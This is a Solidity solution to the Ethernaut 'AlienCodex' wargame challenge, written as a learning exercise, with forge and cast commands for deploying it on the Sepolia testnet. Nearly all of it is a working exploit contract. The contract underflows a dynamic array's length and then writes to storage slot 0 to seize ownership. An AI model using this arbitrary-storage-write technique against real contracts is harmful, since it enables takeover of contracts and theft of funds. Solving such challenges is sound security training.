// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

/* Marcos Broc
* Zaragoza, Spain - 10/12/2026
* Refreshing my knowledge of Solidity and smart contracts
* by solving all of the Ethernaut challenges.
*/

/*
> forge create AlienCodexHack --account updraft --rpc-url ${SEPOLIA_RPC_URL} --broadcast
> cast send ${ALIEN_CODEX_HACK_ADDRESS} --rpc-url ${SEPOLIA_RPC_URL} --account updraft
    "takeOverCodex(address,address)" ${OWN_ADDRESS} ${ALIEN_CODEX_INSTANCE_ADDRESS}
*/

interface IAlienCodex {
    function makeContact() external;
    function retract() external;
    function revise(uint256, bytes32) external;
}

contract AlienCodexHack {
    /**
     * @param dominationAddress The EOA that will be taking over (the Ethernaut player wallet address)
     * @param alienCodexAddress The Ethernaut contract instance
     */
    function takeOverCodex(address dominationAddress, address alienCodexAddress) public {
        IAlienCodex iAlienCodex = IAlienCodex(alienCodexAddress);

        // Fulfill modifier's check
        iAlienCodex.makeContact();

        // Currently, codex.length = 0, we make it underflow so that codex.length = 2^256
        // You can only do this if Solidity version < 0.8.0, since >= 0.8.0 has built-in overflow/underflow checks
        iAlienCodex.retract();

        // When calculating the array index for slot 0, avoid number overflow by doing max-keccak(1)+1 instead of max+1-keccak(1)
        uint256 arrayIndexForSlotZero = type(uint256).max - uint256(keccak256(abi.encode(uint256(1)))) + 1;

        // Overwrite array index located in slot 0, where the owner address is located
        uint256 slotToHack = 0;
        iAlienCodex.revise(arrayIndexForSlotZero + slotToHack, bytes32(uint256(uint160(dominationAddress))));
    }
}
